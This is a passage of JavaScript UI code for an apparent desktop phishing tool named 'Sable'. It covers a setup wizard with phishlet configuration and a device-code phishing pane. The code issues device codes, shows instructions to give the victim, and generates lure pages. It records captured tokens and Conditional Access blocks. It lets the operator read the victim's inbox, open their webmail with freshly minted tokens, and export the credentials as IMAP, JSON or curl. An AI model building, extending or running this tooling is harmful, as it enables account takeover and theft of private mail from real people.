      wizardCheck('#wz-port-check', res.warning || 'ports accepted', res.warning ? 'warn' : 'ok');
      return true;
    }
    if (wizard.step === 3) {
      const patch = currentPatch();
      const res = await window.api.setup.save(patch);
      if (!res.ok) {
        wizardCheck('#wz-cert-check', res.error, 'bad');
        return false;
      }
      if (patch.certMode === 'self-signed') {
        wizardCheck('#wz-cert-check', 'self-signed CA will be generated on first use', 'ok');
        return true;
      }
      wizardCheck('#wz-cert-check', 'ACME settings saved; issue the certificate from the certs pane', 'ok');
      return true;
    }
    return true;
  }

  $('#wz-cert-mode').addEventListener('change', syncAcmeVisibility);

  $('#wz-dns').addEventListener('click', async () => {
    wizardCheck('#wz-domain-check', 'resolving…');
    try {
      const res = await window.api.setup.dns(currentDomain());
      if (!res.ok) return wizardCheck('#wz-domain-check', res.reason || 'DNS check failed', 'bad');
      const lines = res.results.map((r) => `${r.name} → ${r.addresses.join(', ') || 'none'}`);
      wizardCheck('#wz-domain-check', lines.join(' · '), 'ok');
    } catch (err) {
      wizardCheck('#wz-domain-check', `DNS check failed: ${err.message}`, 'bad');
    }
  });

  $('#wz-back').addEventListener('click', () => {
    if (wizard.step > 1) {
      wizard.step--;
      renderWizardStep();
    }
  });

  $('#wz-next').addEventListener('click', async () => {
    // A click while a previous validation is still in flight would advance two
    // steps (the wizard persists settings per step, which is async).
    if (wizard.busy) return;
    wizard.busy = true;
    $('#wz-next').disabled = true;
    try {
      const ok = await validateWizardStep();
      if (!ok) return;
      if (wizard.step < wizard.total) {
        wizard.step++;
        if (wizard.step === 4) renderWizardPhishlets();
        renderWizardStep();
        return;
      }
      const res = await window.api.setup.complete(currentPatch());
      if (!res.ok) return wizardCheck('#wz-final-check', res.error, 'bad');
      closeWizard();
      state.status = res.status;
      renderStatus();
      await refreshAll();
      toast('Setup complete — engine restarted on the new settings');
    } finally {
      wizard.busy = false;
      renderWizardStep();
    }
  });

  $('#wz-skip').addEventListener('click', async () => {
    await window.api.setup.complete(currentPatch());
    closeWizard();
    toast('Wizard skipped; current settings kept');
  });

  function closeWizard() {
    const dialog = $('#wizard');
    if (dialog && dialog.open) dialog.close();
    wizard.open = false;
  }

  async function openWizard() {
    await loadWizard();
    wizard.step = 1;
    wizard.busy = false;
    renderWizardStep();
    const dialog = $('#wizard');
    if (!dialog.open) dialog.showModal();
    wizard.open = true;
  }

  // Add a permanent entry point so the wizard is re-runnable.
  (function addWizardButton() {
    const actions = document.querySelector('.topbar-actions');
    if (!actions || document.getElementById('btn-wizard')) return;
    const btn = document.createElement('button');
    btn.className = 'btn ghost';
    btn.id = 'btn-wizard';
    btn.textContent = 'Setup';
    btn.addEventListener('click', openWizard);
    actions.insertBefore(btn, actions.firstChild);
  })();

  // ------------------------------------------------------------- device code

  const dc = {
    sessions: [],
    selected: null,
    detail: null,
    describe: null,
    mail: null,
    mailOpen: null,
    identity: null,
    identities: [],
    tick: null
  };

  function dcFmtRemaining(ms) {
    const s = Math.max(0, Math.floor((ms || 0) / 1000));
    return `${String(Math.floor(s / 60)).padStart(2, '0')}:${String(s % 60).padStart(2, '0')}`;
  }

  async function dcRefresh() {
    dc.describe = await window.api.dc.describe();
    dc.sessions = (dc.describe && dc.describe.sessions) || [];
    dc.identities = await window.api.dc.identities();
    renderDcList();
  }

  function renderDcList() {
    const list = document.getElementById('dc-list');
    if (!list) return;
    document.getElementById('dc-count').textContent = dc.sessions.length;
    if (dc.sessions.length === 0) {
      list.innerHTML = '<li class="empty">No device codes yet.</li>';
    } else {
      list.innerHTML = dc.sessions.map((s) => {
        const active = dc.selected === s.id ? 'active' : '';
        const pill = s.status === 'captured'
          ? `<span class="dc-pill ${esc(s.score || 'green')}">${esc(s.score || 'captured')}</span>`
          : `<span class="dc-pill pending">${esc(s.status)}</span>`;
        return `<li class="${active}" data-dc="${esc(s.id)}">
          <div class="s-row">
            <span class="s-host">${esc(s.provider)} ${s.userCode ? `&middot; ${esc(s.userCode)}` : ''}</span>
            ${pill}
          </div>
          <div class="s-meta">
            <span>${esc(s.upn || 'no account yet')}</span>
            ${s.remainingMs ? `<span>${dcFmtRemaining(s.remainingMs)}</span>` : ''}
          </div>
        </li>`;
      }).join('');
      list.querySelectorAll('li[data-dc]').forEach((li) => {
        li.addEventListener('click', () => dcSelect(li.dataset.dc));
      });
    }

    const idents = document.getElementById('dc-idents');
    idents.innerHTML = dc.identities.length === 0
      ? ''
      : `<h4>Identities (merged by UPN)</h4>${dc.identities.map((i) => `
          <div class="id" data-id="${esc(i.id)}"><b>${esc(i.upn)}</b> <span>${esc(i.provider)}</span></div>`).join('')}`;
    idents.querySelectorAll('[data-id]').forEach((el) => {
      el.addEventListener('click', () => dcOpenIdentity(el.dataset.id));
    });
  }

  async function dcSelect(sessionId) {
    dc.selected = sessionId;
    dc.detail = await window.api.dc.detail(sessionId);
    dc.mail = null;
    dc.mailOpen = null;
    renderDcList();
    renderDcDetail();
  }

  async function dcOpenIdentity(identityId) {
    dc.identity = await window.api.dc.identity(identityId);
    dc.selected = null;
    renderDcList();
    renderDcIdentity();
  }

  function dcRenderCountdown() {
    const el = document.getElementById('dc-countdown');
    if (!el || !dc.detail || !dc.detail.expiresAt || dc.detail.status === 'captured') return;
    const left = dc.detail.expiresAt - Date.now();
    el.innerHTML = left > 0
      ? `expires in <b>${dcFmtRemaining(left)}</b>`
      : 'code expired';
    el.classList.toggle('expired', left <= 0);
  }

  // Re-render the countdown once a second while the pane is visible, without
  // re-fetching anything.
  function dcEnsureTicker() {
    if (dc.tick) return;
    dc.tick = setInterval(() => {
      const visible = document.getElementById('pane-devicecode').classList.contains('active');
      if (!visible) return;
      dcRenderCountdown();
      for (const s of dc.sessions) if (s.expiresAt) s.remainingMs = Math.max(0, s.expiresAt - Date.now());
      renderDcList();
    }, 1000);
  }

  function renderDcDetail() {
    const panel = document.getElementById('dc-detail');
    const d = dc.detail;
    if (!d) {
      panel.innerHTML = '<div class="empty-state">Select a device code.</div>';
      return;
    }
    const captured = d.status === 'captured';
    const err = d.lastError;
    const assessment = d.assessment;

    const ca = d.ca;
    const caTitle = ca && (ca.subtype === 'CA_REQUIRES_DEVICE'
      ? 'Conditional Access: a managed device is required'
      : ca.subtype === 'CA_BLOCKED_FLOW'
        ? 'Conditional Access: the device-code flow is blocked'
        : 'Blocked by Conditional Access');
    const caHtml = ca ? `
      <div class="dc-err">
        <strong>${esc(caTitle)}</strong>
        <p>${esc(ca.detail || '')}</p>
        <code>${esc(ca.code || 'AADSTS53003')}${ca.requiresDevice ? ' / device-state' : ''} / terminal</code>
        ${ca.raw ? `<pre style="margin:6px 0 0;white-space:pre-wrap;word-break:break-word;font-size:11.5px;color:#6b7480">${esc(ca.raw)}</pre>` : ''}
        <p style="margin-top:6px"><em>Victim copy:</em> ${esc(ca.victimCopy || '')}</p>
      </div>` : '';

    const errHtml = err ? `
      <div class="dc-err">
        <strong>${esc(err.title || err.code)}</strong>
        <p>${esc(err.detail || '')}</p>
        <code>${esc(err.code)}${err.httpStatus ? ` / http ${err.httpStatus}` : ''}${err.known === false ? ' / unrecognised' : ''}</code>
        ${err.hint ? `<p style="margin-top:6px">${esc(err.hint)}</p>` : ''}
      </div>` : '';

    const codeHtml = d.userCode ? `
      <div class="dc-code" id="dc-code">${esc(d.userCode)}</div>
      <div class="dc-link"><a href="#" id="dc-open-verify">${esc(d.verificationShort || d.verificationUri)}</a></div>
      <div class="dc-count" id="dc-countdown"></div>
      <div class="actions" style="justify-content:center;margin-bottom:16px">
        <button class="btn" id="dc-copy-code">Copy code</button>
        <button class="btn ghost" id="dc-copy-link">Copy link</button>
      </div>` : '';

    const scoreHtml = d.score ? `
      <div class="section">
        <h3>Detection indicators</h3>
        <div class="dc-note">
          Score <span class="dc-pill ${esc(d.score)}">${esc(d.score)}</span>
          ${assessment && assessment.advice ? `<br>${esc(assessment.advice)}` : ''}
        </div>
        ${assessment && assessment.reasons && assessment.reasons.length ? `<ul class="dc-steps">${assessment.reasons.map((r) => `<li>${esc(r)}</li>`).join('')}</ul>` : ''}
        <dl class="kv">
          <dt>Token type</dt><dd>${esc((assessment && assessment.indicators && assessment.indicators.tokenType) || d.tokenType || '-')}</dd>
          <dt>Refresh token</dt><dd>${d.hasRefreshToken ? 'present' : 'absent'}</dd>
          <dt>Granted scope</dt><dd>${esc(d.scope || '-')}</dd>
          <dt>CA outcome</dt><dd>${esc((assessment && assessment.indicators && assessment.indicators.caOutcome) || 'none')}</dd>
        </dl>
      </div>` : '';

    panel.innerHTML = `
      <div class="detail-head">
        <div>
          <h2>${esc(d.provider)} device code</h2>
          <div class="detail-sub">${esc(d.id)} &middot; ${esc(d.status)}${d.upn ? ` &middot; ${esc(d.upn)}` : ''}</div>
        </div>
        <div class="actions">
          ${captured ? '<button class="btn" id="dc-webmail">Open webmail</button>' : ''}
          ${!captured ? '<button class="btn ghost" id="dc-reissue">New code</button>' : ''}
          <button class="btn ghost" id="dc-lure">Lure page</button>
          <button class="btn ghost" id="dc-savelure">Save lure</button>
          ${d.status === 'pending' && !ca ? '<button class="btn ghost" id="dc-mark-ca">CA blocked?</button>' : ''}
          ${d.status === 'pending' ? '<button class="btn danger" id="dc-cancel">Cancel</button>' : ''}
        </div>
      </div>

      ${errHtml}
      ${caHtml}
      ${codeHtml}
      ${scoreHtml}

      ${captured ? `
      <div class="section">
        <h3>Use the capture</h3>
        <div class="actions">
          <button class="btn ghost" id="dc-mail">Read mail in-app</button>
          <button class="btn ghost" id="dc-imap">Export IMAP/SMTP</button>
          <button class="btn ghost" id="dc-json">Export JSON</button>
          <button class="btn ghost" id="dc-curl">Export curl</button>
        </div>
      </div>
      <div id="dc-mail-pane"></div>` : `
      <div class="section">
        <h3>Instructions to give the victim</h3>
        <ol class="dc-steps">${(d.instructions || []).map((i) => `<li>${esc(i)}</li>`).join('')}</ol>
        <div class="dc-note">${esc(d.scopeNote || '')}</div>
      </div>`}
    `;

    const on = (id, fn) => {
      const el = document.getElementById(id);
      if (el) el.addEventListener('click', fn);
    };
    on('dc-copy-code', async () => { await window.api.clipboard(d.userCode); toast('Code copied'); });
    on('dc-copy-link', async () => { await window.api.clipboard(d.verificationUri); toast('Link copied'); });
    on('dc-open-verify', async (e) => { e.preventDefault(); await window.api.openExternal(d.verificationUri); });
    on('dc-reissue', async () => { await window.api.dc.reissue(d.id); await dcSelect(d.id); toast('New code issued'); });
    on('dc-cancel', async () => { await window.api.dc.cancel(d.id); await dcRefresh(); await dcSelect(d.id); });
    on('dc-mark-ca', async () => {
      const line = (window.prompt('CA subtype - type "flow", "other", or leave blank for device-state', 'device') || '').toLowerCase();
      const subtype = /flow/.test(line) ? 'CA_BLOCKED_FLOW' : /other|unknown/.test(line) ? 'CA_BLOCKED' : 'CA_REQUIRES_DEVICE';
      await window.api.dc.markCa(d.id, subtype);
      await dcRefresh();
      await dcSelect(d.id);
      toast('Conditional Access block recorded');
    });
    on('dc-lure', async () => {
      const r = await window.api.dc.lure(d.id, {});
      const w = window.open('', '_blank');
      if (w) { w.document.write(r.html); w.document.close(); }
      toast(`Lure written${r.filename ? `: ${r.filename}` : ''}`);
    });
    on('dc-savelure', async () => {
      const r = await window.api.dc.saveLure(d.id, {});
      toast(r.canceled ? 'Save cancelled' : `Saved to ${r.savedTo}`);
    });
    on('dc-webmail', async () => {
      try {
        const r = await window.api.dc.openWebmail(d.id);
        toast(`Opened ${r.webmail}${r.minted ? ' (fresh token minted)' : ''}`);
      } catch (e) { toast(`Open webmail failed: ${e.message}`, true); }
    });
    on('dc-mail', () => dcLoadMail(d.id));
    on('dc-imap', async () => { const r = await window.api.dc.export(d.id, 'mailconfig'); toast(`IMAP config copied (${r.filename})`); });
    on('dc-json', async () => { const r = await window.api.dc.export(d.id, 'json'); toast(`JSON copied (${r.filename})`); });
    on('dc-curl', async () => { const r = await window.api.dc.export(d.id, 'curl'); toast(`curl copied (${r.filename})`); });

    dcRenderCountdown();
    dcEnsureTicker();
  }

  async function dcLoadMail(sessionId) {
    const pane = document.getElementById('dc-mail-pane');
    pane.innerHTML = '<div class="muted small" style="margin-top:10px">Loading mail…</div>';
    const res = await window.api.dc.listMail(sessionId, 25);
    if (!res.ok) {
      pane.innerHTML = `<div class="dc-err"><strong>${esc(res.error.title)}</strong><p>${esc(res.error.detail)}</p><code>${esc(res.error.code)}</code></div>`;
      return;
    }
    dc.mail = res.items || [];
    if (dc.mail.length === 0) {
      pane.innerHTML = '<div class="muted small">No messages.</div>';
      return;
    }
    pane.innerHTML = `
      <div class="section">
        <h3>Inbox (${dc.mail.length})</h3>
        <div class="mail-list">${dc.mail.map((m) => `
          <div class="mail-row" data-mail="${esc(m.id)}">
            <span class="subj">${esc(m.subject)}</span>
            <span class="from">${esc(m.from)}</span>
            <span class="when">${m.receivedAt ? new Date(m.receivedAt).toLocaleString() : ''}</span>
          </div>`).join('')}</div>
        <div id="dc-mail-body"></div>
      </div>`;
    pane.querySelectorAll('[data-mail]').forEach((row) => {
      row.addEventListener('click', () => dcOpenMail(sessionId, row.dataset.mail));
    });
  }

  async function dcOpenMail(sessionId, id) {
    const body = document.getElementById('dc-mail-body');
    body.innerHTML = '<div class="muted small">Loading…</div>';
    const res = await window.api.dc.readMail(sessionId, id);
    if (!res.ok) {
      body.innerHTML = `<div class="dc-err"><strong>${esc(res.error.title)}</strong><p>${esc(res.error.detail)}</p></div>`;
      return;
    }
    const m = res.message;
    body.innerHTML = `
      <div class="mail-body">
        <div class="kv"><dt>From</dt><dd>${esc(m.from)}</dd>
        <dt>Subject</dt><dd>${esc(m.subject)}</dd>
        <dt>Date</dt><dd>${esc(m.receivedAt || '')}</dd></div>
        <hr style="border:0;border-top:1px solid var(--line);margin:10px 0">
        ${m.html
          ? `<div>${m.html}</div>`
          : `<pre>${esc(m.text || m.preview || '')}</pre>`}
      </div>`;
  }

  function renderDcIdentity() {
    const panel = document.getElementById('dc-detail');
    const i = dc.identity;
    if (!i) return;
    panel.innerHTML = `
      <div class="detail-head">
        <div>
          <h2>${esc(i.upn)}</h2>
          <div class="detail-sub">identity &middot; first seen ${new Date(i.created_at).toLocaleString()}</div>
        </div>
      </div>
      <div class="section">
        <h3>Sessions merged onto this identity (${i.sessions.length})</h3>
        <div class="id-sessions">${i.sessions.map((s) => `
          <div class="row">
            <span>${esc(s.method)} / ${esc(s.provider)} ${s.score ? `(${esc(s.score)})` : ''}</span>
            <span class="m">${esc(s.id)} &middot; ${esc(s.status)}</span>
          </div>`).join('')}</div>
        <div class="dc-note" style="margin-top:12px">
          Proxy and device-code sessions are never merged. They meet here, at the identity layer, keyed by UPN.
        </div>
      </div>`;
  }

  function renderDcConfig() {
    const el = document.getElementById('dc-idents');
    if (!el || !dc.describe) return;
    el.insertAdjacentHTML('afterbegin', `
      <h4 style="margin-top:8px">Client config</h4>
      ${(dc.describe.providers || []).map((p) => `
        <div style="margin-bottom:6px">
          <div class="muted" style="font-size:10.5px">${esc(p.label)}${p.hasSecret ? ' (+secret)' : ''}</div>
          <input data-dc-cfg="${esc(p.id)}" value="${esc(p.clientId)}" style="width:100%;background:#0d1014;border:1px solid var(--line);color:var(--text);border-radius:5px;font-size:11px;padding:3px 6px;font-family:var(--mono)">
        </div>`).join('')}
      <button class="btn ghost small" id="dc-save-cfg" style="width:100%">Save client ids</button>
    `);
    const btn = document.getElementById('dc-save-cfg');
    if (btn) {
      btn.addEventListener('click', async () => {
        const patch = {};
        document.querySelectorAll('[data-dc-cfg]').forEach((inp) => {
          patch[inp.dataset.dcCfg] = { clientId: inp.value.trim() };
        });
        await window.api.dc.config(patch);
        await dcRefresh();
        toast('Client ids saved');
      });
    }
  }

  document.querySelectorAll('[data-dc-new]').forEach((b) => {
    b.addEventListener('click', async () => {
      const r = await window.api.dc.begin(b.dataset.dcNew, {});
      await dcRefresh();
      await dcSelect(r.sessionId);
      toast(`${b.dataset.dcNew} device code requested`);
    });
  });

  window.api.on('engine:devicecode', (update) => {
    if (!dc.selected || update.sessionId === dc.selected) {
      dcRefresh().then(() => {
        if (dc.selected) window.api.dc.detail(dc.selected).then((d) => { dc.detail = d; renderDcDetail(); });
      });
    } else {
      dcRefresh();
    }
    if (update.phase === 'authorized') toast('Device code authorised');
    if (update.phase === 'expired') toast('Code expired — a new one was issued', true);
    if (update.phase === 'error' && update.error) toast(update.error.title || 'Device-code error', true);
  });

  // Boot.
  (async function boot() {
    try {
      const info = await window.api.info();
      document.documentElement.dataset.ready = 'true';
      document.title = `Sable ${info.version}`;
      await refreshAll();
      // First-run convenience: if the engine is still starting, poll once.
      if (!state.status.started) {
        setTimeout(async () => {
          state.status = await window.api.engine.status();
          renderStatus();
          if (state.status.started) refreshAll();
        }, 1200);
      }
      // First run: open the wizard once the window is up.
      try {
        const setup = await window.api.setup.status();
        if (setup.needsSetup) {
          setTimeout(() => openWizard(), 400);
        }
      } catch (err) {
        // A setup failure must never block the main UI.
      }
    } catch (err) {
      toast(`Renderer boot failed: ${err.message}`, true);
    }
  })();

  // Exposed for the smoke run, which drives the renderer through this object.
  window.__sableRenderer = {
    state,
    dc: {
      refresh: dcRefresh,
      select: dcSelect,
      list: () => dc.sessions,
      detail: () => dc.detail,
      openIdentity: dcOpenIdentity
    },
    refreshAll,
    openWizard,
    closeWizard,
    wizard,
    selectSession,
    renderDetail,
    renderSessions,
    renderLog
  };
})();
